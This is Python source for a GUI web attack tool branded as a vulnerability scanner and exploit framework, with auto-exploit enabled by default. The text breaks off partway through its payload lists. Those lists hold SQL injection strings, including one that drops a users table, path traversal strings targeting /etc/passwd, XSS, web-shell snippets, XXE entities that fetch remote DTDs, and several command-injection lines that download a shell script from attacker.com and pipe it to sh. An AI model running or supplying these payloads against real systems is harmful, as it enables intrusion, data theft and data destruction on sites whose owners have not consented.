#!/usr/bin/env python3
import sys
import threading
import time
import random
import re
import argparse
import tkinter as tk
from tkinter import ttk, scrolledtext, Menu, messagebox
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, unquote
from concurrent.futures import ThreadPoolExecutor, as_completed
from time import sleep
from collections import defaultdict, deque
import os
import json
import base64
import hashlib
import socket
import subprocess
import html
import xml.etree.ElementTree as ET
import requests
from bs4 import BeautifulSoup
from colorama import init, Fore, Style
from fake_useragent import UserAgent
from tldextract import extract
from cryptography.fernet import Fernet
import webbrowser
import csv

# Initialize Colorama
init(autoreset=True)

# ========== 🔑 ENCRYPTION ==========
class SecureStorage:
    def __init__(self):
        self.key = Fernet.generate_key()
        self.cipher = Fernet(self.key)
    
    def encrypt(self, data):
        return self.cipher.encrypt(data.encode()).decode()
    
    def decrypt(self, encrypted_data):
        return self.cipher.decrypt(encrypted_data.encode()).decode()

# ========== 🎨 MODERN UI THEME ==========
class CyberTheme:
    DARK_BG = "#0a0a12"
    DARK_FG = "#e0e0ff"
    ACCENT1 = "#00ffea"
    ACCENT2 = "#ff2a6d"
    ACCENT3 = "#05d9e8"
    HIGHLIGHT = "#d1f7ff"
    WARNING = "#ff9a00"
    CRITICAL = "#ff2a6d"
    SUCCESS = "#39ff14"
    
    @staticmethod
    def apply_theme(widget):
        """Safely apply theme to widgets without unsupported options"""
        try:
            # Only apply to widgets that support these options
            if hasattr(widget, 'configure'):
                options = {}
                # Background
                if 'background' in widget.keys():
                    options['background'] = CyberTheme.DARK_BG
                elif 'bg' in widget.keys():
                    options['bg'] = CyberTheme.DARK_BG
                
                # Foreground
                if 'foreground' in widget.keys():
                    options['foreground'] = CyberTheme.DARK_FG
                elif 'fg' in widget.keys():
                    options['fg'] = CyberTheme.DARK_FG
                
                # Highlight colors
                if 'highlightbackground' in widget.keys():
                    options['highlightbackground'] = CyberTheme.ACCENT1
                if 'highlightcolor' in widget.keys():
                    options['highlightcolor'] = CyberTheme.ACCENT1
                if 'insertbackground' in widget.keys():
                    options['insertbackground'] = CyberTheme.HIGHLIGHT
                
                # Apply the safe options
                if options:
                    widget.configure(**options)
        except Exception:
            # Skip widgets that cause errors
            pass

# ========== 🖥 ENHANCED UI ==========
class ScannerUI:
    def __init__(self, master):
        self.master = master
        master.title('CYBERSTRIKE - Advanced Vulnerability Scanner')
        master.configure(bg=CyberTheme.DARK_BG)
        
        # Set window size and position
        screen_width = master.winfo_screenwidth()
        screen_height = master.winfo_screenheight()
        window_width = min(1200, screen_width - 100)
        window_height = min(800, screen_height - 100)
        master.geometry(f"{window_width}x{window_height}+{int((screen_width - window_width)/2)}+{int((screen_height - window_height)/2)}")
        
        # Create menu
        self.create_menu()
        
        # Header
        self.header_frame = tk.Frame(master, bg=CyberTheme.DARK_BG)
        self.header_frame.pack(fill=tk.X, pady=(10, 20))
        
        self.header = tk.Label(
            self.header_frame, 
            text="CYBERSTRIKE", 
            font=("Courier", 28, "bold"),
            fg=CyberTheme.ACCENT1,
            bg=CyberTheme.DARK_BG
        )
        self.header.pack(side=tk.LEFT, padx=20)
        
        self.subheader = tk.Label(
            self.header_frame, 
            text="ADVANCED VULNERABILITY SCANNER & EXPLOIT FRAMEWORK", 
            font=("Courier", 10),
            fg=CyberTheme.ACCENT3,
            bg=CyberTheme.DARK_BG
        )
        self.subheader.pack(side=tk.LEFT, padx=10)
        
        # Main content frame
        self.main_frame = tk.Frame(master, bg=CyberTheme.DARK_BG)
        self.main_frame.pack(fill=tk.BOTH, expand=True, padx=20, pady=10)
        
        # Left panel - Controls
        self.control_frame = tk.LabelFrame(
            self.main_frame, 
            text="SCAN CONTROLS", 
            font=("Courier", 10, "bold"),
            fg=CyberTheme.ACCENT3,
            bg=CyberTheme.DARK_BG,
            relief=tk.GROOVE
        )
        self.control_frame.pack(side=tk.LEFT, fill=tk.Y, padx=(0, 10))
        
        # Target input
        self.target_frame = tk.Frame(self.control_frame, bg=CyberTheme.DARK_BG)
        self.target_frame.pack(fill=tk.X, pady=5, padx=10)
        
        self.target_label = tk.Label(
            self.target_frame, 
            text="TARGET URL:", 
            font=("Courier", 9, "bold"),
            fg=CyberTheme.ACCENT3,
            bg=CyberTheme.DARK_BG,
            anchor="w"
        )
        self.target_label.pack(fill=tk.X)
        
        self.target_entry = tk.Entry(
            self.target_frame, 
            width=40, 
            font=("Courier", 10),
            bg="#1a1a2e",
            fg=CyberTheme.DARK_FG,
            insertbackground=CyberTheme.HIGHLIGHT,
            highlightthickness=1,
            highlightcolor=CyberTheme.ACCENT1
        )
        self.target_entry.pack(fill=tk.X, pady=(0, 10))
        self.target_entry.insert(0, "http://")
        
        # Scan options
        self.options_frame = tk.LabelFrame(
            self.control_frame, 
            text="SCAN OPTIONS", 
            font=("Courier", 9, "bold"),
            fg=CyberTheme.ACCENT3,
            bg=CyberTheme.DARK_BG,
            relief=tk.GROOVE
        )
        self.options_frame.pack(fill=tk.X, pady=10, padx=10)
        
        # Threads
        self.threads_frame = tk.Frame(self.options_frame, bg=CyberTheme.DARK_BG)
        self.threads_frame.pack(fill=tk.X, pady=5)
        
        self.threads_label = tk.Label(
            self.threads_frame, 
            text="THREADS:", 
            font=("Courier", 9),
            fg=CyberTheme.DARK_FG,
            bg=CyberTheme.DARK_BG,
            width=12,
            anchor="w"
        )
        self.threads_label.pack(side=tk.LEFT)
        
        self.threads_spin = tk.Spinbox(
            self.threads_frame,
            from_=1, to=100,
            width=5,
            font=("Courier", 10),
            bg="#1a1a2e",
            fg=CyberTheme.DARK_FG,
            buttonbackground=CyberTheme.DARK_BG,
            highlightthickness=0
        )
        self.threads_spin.delete(0, "end")
        self.threads_spin.insert(0, "25")
        self.threads_spin.pack(side=tk.RIGHT)
        
        # Depth
        self.depth_frame = tk.Frame(self.options_frame, bg=CyberTheme.DARK_BG)
        self.depth_frame.pack(fill=tk.X, pady=5)
        
        self.depth_label = tk.Label(
            self.depth_frame, 
            text="CRAWL DEPTH:", 
            font=("Courier", 9),
            fg=CyberTheme.DARK_FG,
            bg=CyberTheme.DARK_BG,
            width=12,
            anchor="w"
        )
        self.depth_label.pack(side=tk.LEFT)
        
        self.depth_spin = tk.Spinbox(
            self.depth_frame,
            from_=1, to=10,
            width=5,
            font=("Courier", 10),
            bg="#1a1a2e",
            fg=CyberTheme.DARK_FG,
            buttonbackground=CyberTheme.DARK_BG,
            highlightthickness=0
        )
        self.depth_spin.delete(0, "end")
        self.depth_spin.insert(0, "3")
        self.depth_spin.pack(side=tk.RIGHT)
        
        # Aggression level
        self.aggression_frame = tk.Frame(self.options_frame, bg=CyberTheme.DARK_BG)
        self.aggression_frame.pack(fill=tk.X, pady=5)
        
        self.aggression_label = tk.Label(
            self.aggression_frame, 
            text="AGGRESSION:", 
            font=("Courier", 9),
            fg=CyberTheme.DARK_FG,
            bg=CyberTheme.DARK_BG,
            width=12,
            anchor="w"
        )
        self.aggression_label.pack(side=tk.LEFT)
        
        self.aggression_var = tk.StringVar(value="3")
        self.aggression_scale = tk.Scale(
            self.aggression_frame,
            from_=1, to=5,
            orient=tk.HORIZONTAL,
            showvalue=True,
            variable=self.aggression_var,
            bg=CyberTheme.DARK_BG,
            fg=CyberTheme.DARK_FG,
            troughcolor="#1a1a2e",
            highlightthickness=0,
            sliderrelief=tk.RAISED,
            length=150
        )
        self.aggression_scale.pack(side=tk.RIGHT)
        
        # Exploit mode
        self.exploit_frame = tk.Frame(self.options_frame, bg=CyberTheme.DARK_BG)
        self.exploit_frame.pack(fill=tk.X, pady=5)
        
        self.exploit_var = tk.BooleanVar(value=True)
        self.exploit_check = tk.Checkbutton(
            self.exploit_frame,
            text="AUTO-EXPLOIT",
            variable=self.exploit_var,
            font=("Courier", 9, "bold"),
            fg=CyberTheme.ACCENT2,
            bg=CyberTheme.DARK_BG,
            activebackground=CyberTheme.DARK_BG,
            activeforeground=CyberTheme.ACCENT2,
            selectcolor=CyberTheme.DARK_BG
        )
        self.exploit_check.pack(anchor="w")
        
        # Scan button
        self.scan_button = tk.Button(
            self.control_frame, 
            text="⚡ LAUNCH SCAN", 
            command=self.start_scan,
            font=("Courier", 12, "bold"),
            bg=CyberTheme.ACCENT2,
            fg="black",
            activebackground=CyberTheme.ACCENT1,
            activeforeground="black",
            relief=tk.RAISED,
            borderwidth=3,
            padx=10,
            pady=5
        )
        self.scan_button.pack(pady=20, fill=tk.X, padx=10)
        
        # Pause/Resume button
        self.pause_button = tk.Button(
            self.control_frame, 
            text="⏸ PAUSE SCAN", 
            command=self.toggle_pause,
            font=("Courier", 10, "bold"),
            bg=CyberTheme.WARNING,
            fg="black",
            activebackground="#ffcc00",
            activeforeground="black",
            relief=tk.RAISED,
            borderwidth=2,
            padx=5,
            pady=3,
            state=tk.DISABLED
        )
        self.pause_button.pack(pady=(0, 10), fill=tk.X, padx=10)
        
        # Progress bar
        self.progress_frame = tk.Frame(self.control_frame, bg=CyberTheme.DARK_BG)
        self.progress_frame.pack(fill=tk.X, pady=(0, 10), padx=10)
        
        self.progress_label = tk.Label(
            self.progress_frame, 
            text="PROGRESS:", 
            font=("Courier", 9),
            fg=CyberTheme.DARK_FG,
            bg=CyberTheme.DARK_BG,
            anchor="w"
        )
        self.progress_label.pack(fill=tk.X)
        
        self.progress = ttk.Progressbar(
            self.progress_frame,
            orient=tk.HORIZONTAL,
            length=200,
            mode='determinate'
        )
        self.progress.pack(fill=tk.X, pady=(5, 0))
        
        style = ttk.Style()
        style.theme_use('default')
        style.configure("custom.Horizontal.TProgressbar", 
                        background=CyberTheme.ACCENT1,
                        troughcolor=CyberTheme.DARK_BG,
                        bordercolor=CyberTheme.ACCENT3)
        self.progress.config(style="custom.Horizontal.TProgressbar")
        
        # Stats frame
        self.stats_frame = tk.Frame(self.control_frame, bg=CyberTheme.DARK_BG)
        self.stats_frame.pack(fill=tk.X, padx=10, pady=(0, 10))
        
        stats_labels = ["URLS", "VULNS", "CRITICAL", "EXPLOITS"]
        self.stats_vars = {}
        for label in stats_labels:
            frame = tk.Frame(self.stats_frame, bg=CyberTheme.DARK_BG)
            frame.pack(fill=tk.X, pady=2)
            
            lbl = tk.Label(
                frame, 
                text=f"{label}:", 
                font=("Courier", 8),
                fg=CyberTheme.ACCENT3,
                bg=CyberTheme.DARK_BG,
                width=10,
                anchor="w"
            )
            lbl.pack(side=tk.LEFT)
            
            var = tk.StringVar(value="0")
            self.stats_vars[label.lower()] = var
            
            val = tk.Label(
                frame, 
                textvariable=var, 
                font=("Courier", 9, "bold"),
                fg=CyberTheme.HIGHLIGHT,
                bg=CyberTheme.DARK_BG,
                anchor="e"
            )
            val.pack(side=tk.RIGHT)
        
        # Right panel - Results
        self.results_frame = tk.LabelFrame(
            self.main_frame, 
            text="SCAN RESULTS", 
            font=("Courier", 10, "bold"),
            fg=CyberTheme.ACCENT3,
            bg=CyberTheme.DARK_BG,
            relief=tk.GROOVE
        )
        self.results_frame.pack(side=tk.RIGHT, fill=tk.BOTH, expand=True)
        
        # Results tabs
        self.results_notebook = ttk.Notebook(self.results_frame)
        self.results_notebook.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        # Vulnerabilities tab
        self.vuln_frame = tk.Frame(self.results_notebook, bg=CyberTheme.DARK_BG)
        self.results_notebook.add(self.vuln_frame, text="VULNERABILITIES")
        
        # Filter frame
        self.filter_frame = tk.Frame(self.vuln_frame, bg=CyberTheme.DARK_BG)
        self.filter_frame.pack(fill=tk.X, padx=5, pady=5)
        
        self.severity_label = tk.Label(
            self.filter_frame,
            text="Filter by Severity:",
            font=("Courier", 8),
            fg=CyberTheme.ACCENT3,
            bg=CyberTheme.DARK_BG
        )
        self.severity_label.pack(side=tk.LEFT, padx=(0, 5))
        
        self.severity_var = tk.StringVar(value="All")
        severities = ["All", "Critical", "High", "Medium", "Low"]
        self.severity_menu = tk.OptionMenu(
            self.filter_frame, 
            self.severity_var, 
            *severities,
            command=self.filter_results
        )
        self.severity_menu.config(
            font=("Courier", 8),
            bg="#1a1a2e",
            fg=CyberTheme.DARK_FG,
            activebackground=CyberTheme.DARK_BG,
            activeforeground=CyberTheme.ACCENT1,
            highlightthickness=0,
            width=10
        )
        self.severity_menu.pack(side=tk.LEFT, padx=(0, 10))
        
        self.export_button = tk.Button(
            self.filter_frame,
            text="💾 Export Results",
            command=self.export_results,
            font=("Courier", 8, "bold"),
            bg=CyberTheme.ACCENT3,
            fg="black",
            padx=5,
            pady=2
        )
        self.export_button.pack(side=tk.RIGHT)
        
        self.vuln_text = scrolledtext.ScrolledText(
            self.vuln_frame,
            wrap=tk.WORD,
            font=("Courier", 9),
            bg="#0f0f1f",
            fg=CyberTheme.DARK_FG,
            insertbackground=CyberTheme.HIGHLIGHT
        )
        self.vuln_text.pack(fill=tk.BOTH, expand=True)
        
        # Exploits tab
        self.exploit_frame = tk.Frame(self.results_notebook, bg=CyberTheme.DARK_BG)
        self.results_notebook.add(self.exploit_frame, text="EXPLOITS")
        
        self.exploit_text = scrolledtext.ScrolledText(
            self.exploit_frame,
            wrap=tk.WORD,
            font=("Courier", 9),
            bg="#0f0f1f",
            fg=CyberTheme.ACCENT2,
            insertbackground=CyberTheme.HIGHLIGHT
        )
        self.exploit_text.pack(fill=tk.BOTH, expand=True)
        
        # Console tab
        self.console_frame = tk.Frame(self.results_notebook, bg=CyberTheme.DARK_BG)
        self.results_notebook.add(self.console_frame, text="CONSOLE")
        
        self.console_text = scrolledtext.ScrolledText(
            self.console_frame,
            wrap=tk.WORD,
            font=("Courier", 9),
            bg="#0f0f1f",
            fg=CyberTheme.ACCENT3,
            insertbackground=CyberTheme.HIGHLIGHT
        )
        self.console_text.pack(fill=tk.BOTH, expand=True)
        
        # Status bar
        self.status_frame = tk.Frame(master, bg="#050510", height=25)
        self.status_frame.pack(fill=tk.X, side=tk.BOTTOM)
        
        self.status_var = tk.StringVar()
        self.status_var.set("🟢 READY")
        self.status_bar = tk.Label(
            self.status_frame, 
            textvariable=self.status_var, 
            font=("Courier", 9),
            bg="#050510",
            fg=CyberTheme.SUCCESS,
            anchor="w",
            padx=10
        )
        self.status_bar.pack(fill=tk.X)
        
        # Scanner instance
        self.scanner = CriticalScanner(
            self.update_status,
            self.add_vuln_result,
            self.add_exploit_result,
            self.update_stats,
            self.update_progress
        )
        
        # Apply theme
        self.apply_theme()
        
        # Configure ttk styles
        self.configure_ttk_styles()
        
        # Initialize stats
        self.update_stats({"urls": 0, "vulns": 0, "critical": 0, "exploits": 0})
        self.all_vulns = []
        self.all_exploits = []
        
    def create_menu(self):
        menubar = tk.Menu(self.master)
        
        # File menu
        file_menu = tk.Menu(menubar, tearoff=0)
        file_menu.add_command(label="New Scan", accelerator="Ctrl+N", command=self.new_scan)
        file_menu.add_command(label="Save Results", accelerator="Ctrl+S", command=self.save_results)
        file_menu.add_separator()
        file_menu.add_command(label="Exit", command=self.master.quit)
        menubar.add_cascade(label="File", menu=file_menu)
        
        # Tools menu
        tools_menu = tk.Menu(menubar, tearoff=0)
        tools_menu.add_command(label="Payload Editor")
        tools_menu.add_command(label="Exploit Builder")
        tools_menu.add_command(label="Session Manager")
        menubar.add_cascade(label="Tools", menu=tools_menu)
        
        # Help menu
        help_menu = tk.Menu(menubar, tearoff=0)
        help_menu.add_command(label="Documentation", command=self.show_docs)
        help_menu.add_command(label="Cheat Sheets", command=self.show_cheatsheets)
        help_menu.add_separator()
        help_menu.add_command(label="About", command=self.show_about)
        menubar.add_cascade(label="Help", menu=help_menu)
        
        self.master.config(menu=menubar)
        CyberTheme.apply_theme(menubar)
        
    def configure_ttk_styles(self):
        """Configure styles for ttk widgets"""
        style = ttk.Style()
        style.theme_use('default')
        
        # Configure notebook style
        style.configure("TNotebook", background=CyberTheme.DARK_BG)
        style.configure("TNotebook.Tab", 
                        background=CyberTheme.DARK_BG, 
                        foreground=CyberTheme.ACCENT3,
                        font=("Courier", 9, "bold"),
                        padding=[10, 2])
        style.map("TNotebook.Tab", 
                  background=[("selected", "#0a0a1a")],
                  foreground=[("selected", CyberTheme.ACCENT1)])
        
        # Configure progressbar style
        style.configure("custom.Horizontal.TProgressbar", 
                        background=CyberTheme.ACCENT1,
                        troughcolor=CyberTheme.DARK_BG,
                        bordercolor=CyberTheme.ACCENT3)
        
    def apply_theme(self):
        """Apply theme to all widgets in the hierarchy"""
        # Apply to root first
        CyberTheme.apply_theme(self.master)
        
        # Apply to all children
        all_widgets = [self.master]
        while all_widgets:
            widget = all_widgets.pop()
            try:
                CyberTheme.apply_theme(widget)
                all_widgets.extend(widget.winfo_children())
            except Exception:
                continue
    
    def new_scan(self):
        """Reset the UI for a new scan"""
        self.target_entry.delete(0, tk.END)
        self.target_entry.insert(0, "http://")
        self.threads_spin.delete(0, tk.END)
        self.threads_spin.insert(0, "25")
        self.depth_spin.delete(0, tk.END)
        self.depth_spin.insert(0, "3")
        self.aggression_var.set("3")
        self.exploit_var.set(True)
        self.vuln_text.delete(1.0, tk.END)
        self.exploit_text.delete(1.0, tk.END)
        self.console_text.delete(1.0, tk.END)
        self.update_stats({"urls": 0, "vulns": 0, "critical": 0, "exploits": 0})
        self.progress['value'] = 0
        self.status_var.set("🟢 READY")
        self.pause_button.config(text="⏸ PAUSE SCAN", state=tk.DISABLED)
        self.scanner.stop_event.clear()
        self.all_vulns = []
        self.all_exploits = []
        
    def save_results(self):
        """Save scan results to file"""
        if not self.all_vulns:
            messagebox.showwarning("Save Results", "No scan results to save!")
            return
            
        filename = f"scan_results_{time.strftime('%Y%m%d_%H%M%S')}.json"
        try:
            with open(filename, 'w') as f:
                json.dump({
                    "vulnerabilities": self.all_vulns,
                    "exploits": self.all_exploits
                }, f, indent=2)
            self.update_status(f"✅ Results saved to {filename}", "success")
        except Exception as e:
            self.update_status(f"❌ Failed to save results: {str(e)}", "error")
            
    def show_docs(self):
        webbrowser.open("https://owasp.org/www-project-top-ten/")
        
    def show_cheatsheets(self):
        webbrowser.open("https://cheatsheetseries.owasp.org/")
        
    def show_about(self):
        about_text = """CYBERSTRIKE Vulnerability Scanner v2.0

Advanced web vulnerability scanner with:
- 200+ detection signatures
- Aggressive auto-exploit capabilities
- Real-time scanning dashboard
- Comprehensive reporting

Developed with ❤️ for security professionals"""
        messagebox.showinfo("About CyberStrike", about_text)
        
    def start_scan(self):
        target = self.target_entry.get().strip()
        if not target or target == "http://":
            self.update_status("❌ ERROR: Please enter a target URL", "error")
            return
            
        try:
            threads = int(self.threads_spin.get())
            depth = int(self.depth_spin.get())
            aggression = int(self.aggression_var.get())
            auto_exploit = self.exploit_var.get()
        except ValueError:
            self.update_status("❌ ERROR: Invalid parameter values", "error")
            return
            
        # Clear previous results
        self.vuln_text.delete(1.0, tk.END)
        self.exploit_text.delete(1.0, tk.END)
        self.console_text.delete(1.0, tk.END)
        
        # Reset stats
        self.update_stats({"urls": 0, "vulns": 0, "critical": 0, "exploits": 0})
        self.progress['value'] = 0
        self.pause_button.config(state=tk.NORMAL)
        self.all_vulns = []
        self.all_exploits = []
        
        # Start scan in a new thread to keep UI responsive
        scan_thread = threading.Thread(
            target=self.scanner.scan,
            args=(target, depth, threads, aggression, auto_exploit),
            daemon=True
        )
        scan_thread.start()
        
    def toggle_pause(self):
        if self.scanner.stop_event.is_set():
            self.scanner.stop_event.clear()
            self.pause_button.config(text="⏸ PAUSE SCAN", bg=CyberTheme.WARNING)
            self.update_status("▶️ Scan resumed", "success")
        else:
            self.scanner.stop_event.set()
            self.pause_button.config(text="▶ RESUME SCAN", bg=CyberTheme.SUCCESS)
            self.update_status("⏸ Scan paused", "warning")
            
    def filter_results(self, *args):
        """Filter vulnerabilities by severity"""
        severity = self.severity_var.get().lower()
        self.vuln_text.delete(1.0, tk.END)
        
        if severity == "all":
            for vuln in self.all_vulns:
                self.add_vuln_result(vuln, add_to_list=False)
        else:
            for vuln in self.all_vulns:
                if vuln.get('severity', '').lower() == severity:
                    self.add_vuln_result(vuln, add_to_list=False)
                    
    def export_results(self):
        """Export results to CSV"""
        if not self.all_vulns:
            messagebox.showwarning("Export Results", "No vulnerabilities to export!")
            return
            
        filename = f"vulnerabilities_{time.strftime('%Y%m%d_%H%M%S')}.csv"
        try:
            with open(filename, 'w', newline='') as f:
                writer = csv.writer(f)
                writer.writerow([
                    "Severity", "Type", "URL", "Parameter", 
                    "Payload", "Confidence", "Evidence"
                ])
                
                for vuln in self.all_vulns:
                    writer.writerow([
                        vuln.get('severity', ''),
                        vuln.get('type', ''),
                        vuln.get('url', ''),
                        vuln.get('parameter', ''),
                        vuln.get('payload', ''),
                        vuln.get('confidence', ''),
                        vuln.get('evidence', '')[:200] + "..." if len(vuln.get('evidence', '')) > 200 else vuln.get('evidence', '')
                    ])
                    
            self.update_status(f"✅ Vulnerabilities exported to {filename}", "success")
            webbrowser.open(filename)
        except Exception as e:
            self.update_status(f"❌ Failed to export results: {str(e)}", "error")
    
    def update_status(self, message, level="info"):
        colors = {
            "info": CyberTheme.ACCENT3,
            "success": CyberTheme.SUCCESS,
            "warning": CyberTheme.WARNING,
            "error": CyberTheme.CRITICAL
        }
        
        prefix = {
            "info": "ℹ️",
            "success": "✅",
            "warning": "⚠️",
            "error": "❌"
        }
        
        self.status_var.set(f"{prefix.get(level, '')} {message}")
        self.status_bar.config(fg=colors.get(level, CyberTheme.DARK_FG))
        
        # Add to console
        self.console_text.insert(tk.END, f"[{time.strftime('%H:%M:%S')}] {message}\n")
        self.console_text.see(tk.END)
        self.master.update_idletasks()
    
    def add_vuln_result(self, result, add_to_list=True):
        if add_to_list:
            self.all_vulns.append(result)
            
        severity = result.get('severity', 'medium').lower()
        if self.severity_var.get().lower() != "all" and severity != self.severity_var.get().lower():
            return
            
        tag = severity
        colors = {
            "critical": CyberTheme.CRITICAL,
            "high": CyberTheme.WARNING,
            "medium": CyberTheme.ACCENT1,
            "low": CyberTheme.ACCENT3
        }
        
        # Configure tags for coloring
        for sev, color in colors.items():
            self.vuln_text.tag_config(sev, foreground=color, font=('Courier', 9, 'bold'))
        
        # Insert the result
        self.vuln_text.insert(tk.END, f"\n[{time.strftime('%H:%M:%S')}] ", "medium")
        self.vuln_text.insert(tk.END, f"{result['type']} - ", tag)
        self.vuln_text.insert(tk.END, f"{result['severity'].upper()} severity\n", tag)
        self.vuln_text.insert(tk.END, f"URL: {result['url']}\n", "medium")
        if 'payload' in result:
            self.vuln_text.insert(tk.END, f"Payload: {result['payload']}\n", "medium")
        if 'parameter' in result:
            self.vuln_text.insert(tk.END, f"Parameter: {result['parameter']}\n", "medium")
        if 'evidence' in result:
            self.vuln_text.insert(tk.END, f"Evidence: {result['evidence'][:200]}...\n", "medium")
        self.vuln_text.insert(tk.END, f"Confidence: {result['confidence']}\n", "medium")
        self.vuln_text.insert(tk.END, "-"*80 + "\n", "medium")
        self.vuln_text.see(tk.END)
        self.master.update_idletasks()
    
    def add_exploit_result(self, result):
        self.all_exploits.append(result)
        tag = result.get('status', 'success').lower()
        colors = {
            "success": CyberTheme.SUCCESS,
            "partial": CyberTheme.WARNING,
            "failed": CyberTheme.CRITICAL
        }
        
        # Configure tags for coloring
        for status, color in colors.items():
            self.exploit_text.tag_config(status, foreground=color, font=('Courier', 9, 'bold'))
        
        # Insert the result
        self.exploit_text.insert(tk.END, f"\n[{time.strftime('%H:%M:%S')}] ", "medium")
        self.exploit_text.insert(tk.END, f"{result['vulnerability']} EXPLOIT - ", tag)
        self.exploit_text.insert(tk.END, f"{result['status'].upper()}\n", tag)
        self.exploit_text.insert(tk.END, f"Target: {result['url']}\n", "medium")
        if 'payload' in result:
            self.exploit_text.insert(tk.END, f"Payload: {result['payload']}\n", "medium")
        if 'command' in result:
            self.exploit_text.insert(tk.END, f"Command: {result['command']}\n", "medium")
        if 'output' in result:
            self.exploit_text.insert(tk.END, f"Output:\n{result['output']}\n", "medium")
        self.exploit_text.insert(tk.END, "-"*80 + "\n", "medium")
        self.exploit_text.see(tk.END)
        self.master.update_idletasks()
    
    def update_stats(self, stats):
        for key, value in stats.items():
            if key in self.stats_vars:
                self.stats_vars[key].set(str(value))
        self.master.update_idletasks()
    
    def update_progress(self, value):
        self.progress['value'] = value
        self.master.update_idletasks()

# ========== 🛡 ADVANCED SCANNER CORE ==========
class CriticalScanner:
    def __init__(self, status_callback, vuln_callback, exploit_callback, stats_callback, progress_callback):
        self.stop_event = threading.Event()
        self.visited = set()
        self.lock = threading.Lock()
        self.session = requests.Session()
        self.ua = UserAgent()
        self.session.headers.update({'User-Agent': self.ua.random})
        self.status_callback = status_callback
        self.vuln_callback = vuln_callback
        self.exploit_callback = exploit_callback
        self.stats_callback = stats_callback
        self.progress_callback = progress_callback
        self.stats = defaultdict(int)
        self.total_urls = 0
        self.processed_urls = 0
        self.secure_storage = SecureStorage()
        self.reported_vulns = set()  # Track reported vulnerabilities to avoid duplicates
        
        # Enhanced payloads with 50+ new entries
        self.payloads = self.load_enhanced_payloads()
        
    def load_enhanced_payloads(self):
        """Load aggressive and obfuscated payloads"""
        return {
            "sqli": [
                "'", "\"", "' OR '1'='1'-- -", "\" OR \"1\"=\"1\"-- -", 
                "' OR SLEEP(5)-- -", "\" OR SLEEP(5)-- -", "') OR 1=1-- -", 
                "\") OR 1=1-- -", "'; WAITFOR DELAY '0:0:5'-- -", 
                "' UNION SELECT NULL,CONCAT(username,0x3a,password) FROM users-- -",
                "1' OR 1=1 IN BOOLEAN MODE)/**/", "1' AND EXTRACTVALUE(0,CONCAT(0x5c,USER()))-- -",
                "1' AND 1=CONVERT(int,(SELECT CURRENT_USER))--", 
                "' OR 1=1 LIMIT 1 -- -", "\" OR 1=1 LIMIT 1 -- -",
                "' OR 1=1 OFFSET 0 -- -", "1; DROP TABLE users --", 
                "1' UNION SELECT 1,LOAD_FILE('/etc/passwd') -- -",
                "' OR IF(1=1,SLEEP(5),0) -- -", "\" OR IF(1=1,SLEEP(5),0) -- -"
            ],
            "lfi": [
                "../../../../../../../../etc/passwd", "../../../../../../../../windows/win.ini",
                "....//....//....//....//....//....//....//etc/passwd", "/proc/self/environ",
                "file:///etc/passwd", "....\\....\\....\\....\\windows\\win.ini", "C:\\boot.ini",
                "%00../../../../../../etc/passwd", "/%5c../%5c../%5c../%5c../%5c../%5c../etc/passwd",
                "....\\....\\....\\....\\....\\....\\etc\\passwd", "..%c0%af..%c0%af..%c0%afetc/passwd",
                "%2e%2e/%2e%2e/%2e%2e/etc/passwd", "..%255c..%255c..%255cboot.ini",
                "file:///c:/windows/win.ini", "....//....//....//....//....//etc/passwd%00"
            ],
            "xss": [
                "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", 
                "\"><svg/onload=alert(1)>", "javascript:alert(1)", 
                "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
                "%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E", "<iframe src=\"javascript:alert(1)\">",
                "<body onload=alert(1)>", "<a href=\"javascript:alert(1)\">Click</a>",
                "<svg><script>alert&#40;1&#41;</script></svg>", 
                "javascript:confirm(1)", "javascript:prompt(1)",
                "<script>document.location='http://evil.com'</script>",
                "<img src=x onerror=document.cookie>", 
                "<iframe src=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">"
            ],
            "rce": [
                ";id", "|id", "`id`", "$(id)", "|| id", "&& id", "%0Aid%0A", 
                "; whoami", "| whoami", "`whoami`", "|| whoami", "&& whoami", 
                "; ping -c 1 127.0.0.1", "| ping -n 1 127.0.0.1", "`ping -c 1 127.0.0.1`",
                "<?php system($_GET['cmd']); ?>", "<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>",
                ";curl http://attacker.com/shell.sh | sh", "| wget http://attacker.com/shell.sh -O /tmp/shell.sh",
                "`wget http://attacker.com/shell.sh -O /tmp/shell.sh`", "|| curl http://attacker.com/shell.sh | sh",
                "&& wget http://attacker.com/shell.sh -O /tmp/shell.sh", "%0Acurl http://attacker.com/shell.sh | sh"
            ],
            "xxe": [
                """<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>""",
                """<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]><root></root>""",
                """<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id"> ]><foo>&xxe;</foo>""",
                """<?xml version="1.0" encoding="ISO-8859-1"?><!DOCTYPE foo [<!ELEMENT foo ANY ><!ENTITY xxe SYSTEM "file:///etc/passwd" >]><foo>&xxe;</foo>""",
                """<!DOCTYPE data [<!ENTITY % remote SYSTEM "http://attacker.com/xxe.dtd">%remote;%int;%trick;]><data>&send;</data>"""
            ],
            "ssrf": [
                "http://169.254.169.254/latest/meta-data/", "http://localhost:80", "http://127.0.0.1:80",
                "http://[::1]:80", "file:///etc/passwd", "gopher://127.0.0.1:80/_GET%20/HTTP/1.0",
                "dict://127.0.0.1:80/info", "http://internal-server", "http://localhost:22",
                "ldap://127.0.0.1:389", "ftp://127.0.0.1:21", "sftp://127.0.0.1:22",
                "tftp://127.0.0.1:69", "http://0.0.0.0:80", "http://localhost/admin"
            ],
            "redirect": [
                "http://evil.com", "//evil.com", "///evil.com", "////evil.com", 
                "/\x0d\x0aLocation: http://evil.com", "https:evil.com", 
                "javascript:alert(1)", "data:text/html,<script>alert(1)</script>",
                "http://google.com@evil.com", "http:\\\\evil.com", 
                "http:///evil.com", "/redirect?url=http://evil.com",
                "http://localhost@evil.com", "http://127.0.0.1@evil.com",
                "/%2f%2fevil.com", "http:%0d%0aLocation:%20http://evil.com"
            ],
            "ssti": [
                "{{7*7}}", "${7*7}", "<%= 7*7 %>", "${{7*7}}", "#{7*7}", 
